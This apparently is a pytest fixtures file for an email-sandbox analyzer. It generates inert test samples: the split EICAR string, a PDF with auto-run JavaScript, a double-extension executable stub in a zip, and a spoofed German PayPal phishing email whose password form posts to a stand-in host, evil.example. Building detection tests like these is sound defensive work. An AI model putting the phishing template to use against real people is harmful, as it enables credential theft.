"""Shared fixtures. All hostile-looking samples are generated here and are harmless."""

from __future__ import annotations

import io
import socketserver
import struct
import threading
import zipfile
from email.message import EmailMessage
from pathlib import Path

import pytest

from mailsandbox.analysis.core import Context, analyze_file
from mailsandbox.config import Settings

FIXTURES = Path(__file__).parent / "fixtures"

# The EICAR test string, split so that no scanner flags this repository.
EICAR = ("X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTI" + "VIRUS-TEST-FILE!$H+H*").encode()

PDF_AUTO_JS = (
    b"%PDF-1.4\n1 0 obj<</Type/Catalog/OpenAction 2 0 R>>endobj\n"
    b"2 0 obj<</S/JavaScript/JS(app.alert(1))>>endobj\ntrailer<</Root 1 0 R>>\n%%EOF"
)


def make_zip(members: dict[str, bytes], compression=zipfile.ZIP_DEFLATED) -> bytes:
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", compression) as zf:
        for name, data in members.items():
            zf.writestr(name, data)
    return buffer.getvalue()


def mark_zip_encrypted(blob: bytes) -> bytes:
    """Set the 'encrypted' flag bit on every entry (enough for detection tests)."""
    data = bytearray(blob)
    for signature, flag_offset in ((b"PK\x03\x04", 6), (b"PK\x01\x02", 8)):
        start = 0
        while (pos := data.find(signature, start)) != -1:
            data[pos + flag_offset] |= 0x01
            start = pos + 4
    return bytes(data)


def phishing_mail() -> bytes:
    msg = EmailMessage()
    msg["From"] = '"PayPal Service <service@paypal.com>" <billing@secure-pay.example>'
    msg["To"] = "opfer@example.org"
    msg["Subject"] = "Ihr Konto wurde eingeschränkt"
    msg["Reply-To"] = "support@other-domain.example"
    msg["Authentication-Results"] = (
        "mx.example.org; spf=fail smtp.mailfrom=secure-pay.example; dkim=none; "
        "dmarc=fail header.from=secure-pay.example")
    msg["Received"] = "from mail.secure-pay.example by mx.example.org; Sat, 19 Dec 2026 10:00:00 +0000"
    msg.set_content("Bitte anmelden: http://192.168.4.7/login")
    msg.add_alternative(
        '<html><head><script>alert(1)</script></head><body onload="x()">'
        '<p>Bitte <a href="http://login.evil.example/paypal">https://www.paypal.com/signin</a> bestätigen.</p>'
        '<img src="http://tracker.example/pixel.gif" width=1 height=1>'
        '<form action="http://evil.example/post"><input type=password name=p></form>'
        "</body></html>", subtype="html")
    msg.add_attachment(
        make_zip({"Rechnung.pdf.exe": b"MZ" + b"\x00" * 100, "eicar.com": EICAR}),
        maintype="application", subtype="zip", filename="Rechnung.zip")
    msg.add_attachment(PDF_AUTO_JS, maintype="application", subtype="pdf", filename="info.pdf")
    return msg.as_bytes()


def clean_mail() -> bytes:
    msg = EmailMessage()
    msg["From"] = "Buchhaltung <rechnung@firma.example>"
    msg["To"] = "kunde@example.org"
    msg["Subject"] = "Rechnung 4711"
    msg["Authentication-Results"] = "mx.example.org; spf=pass; dkim=pass; dmarc=pass"
    msg["Received"] = "from mail.firma.example by mx.example.org; Sat, 19 Dec 2026 10:00:00 +0000"
    msg.set_content("Anbei die Rechnung. Portal: https://firma.example/portal")
    msg.add_alternative(
        '<p>Anbei die <b>Rechnung</b>. <a href="https://firma.example/portal">Kundenportal</a></p>',
        subtype="html")
    msg.add_attachment(b"Position 1: 100 EUR\n", maintype="text", subtype="plain", filename="posten.txt")
    return msg.as_bytes()


@pytest.fixture
def analyze(tmp_path):
    """Run the in-process analysis (no rendering) and return the root node."""
    def run(data: bytes, name: str, **kwargs) -> dict:
        ctx = Context(tmp_path / "out", tmp_path / "work", allow_render=False, **kwargs)
        return analyze_file(ctx, data, name)
    return run


def codes(node: dict) -> set[str]:
    """All finding codes in a node tree."""
    found = {f["code"] for f in node.get("findings", [])}
    for child in node.get("children", []):
        found |= codes(child)
    return found


@pytest.fixture
def settings(tmp_path) -> Settings:
    s = Settings()
    s.data_dir = tmp_path / "data"
    s.work_dir = tmp_path / "work"
    s.clamd_host = s.clamd_socket = ""
    s.analyzer_url = ""
    s.auth_password = ""
    s.allowed_hosts = ["testserver"]
    s.retention_hours = 72
    return s


class _FakeClamdHandler(socketserver.BaseRequestHandler):
    def handle(self):
        command = b""
        while not command.endswith(b"\x00"):
            byte = self.request.recv(1)
            if not byte:
                return
            command += byte
        if command == b"zPING\x00":
            self.request.sendall(b"PONG\x00")
        elif command == b"zVERSION\x00":
            self.request.sendall(b"ClamAV 0.0.0/test\x00")
        elif command == b"zINSTREAM\x00":
            body = b""
            while True:
                header = self._exact(4)
                (length,) = struct.unpack(">I", header)
                if length == 0:
                    break
                body += self._exact(length)
            reply = b"stream: Test.EICAR FOUND\x00" if EICAR in body else b"stream: OK\x00"
            self.request.sendall(reply)

    def _exact(self, count: int) -> bytes:
        data = b""
        while len(data) < count:
            chunk = self.request.recv(count - len(data))
            if not chunk:
                raise ConnectionError
            data += chunk
        return data


@pytest.fixture
def fake_clamd():
    """A stand-in clamd speaking the real INSTREAM wire protocol."""
    server = socketserver.ThreadingTCPServer(("127.0.0.1", 0), _FakeClamdHandler)
    server.daemon_threads = True
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    yield server.server_address
    server.shutdown()
    server.server_close()
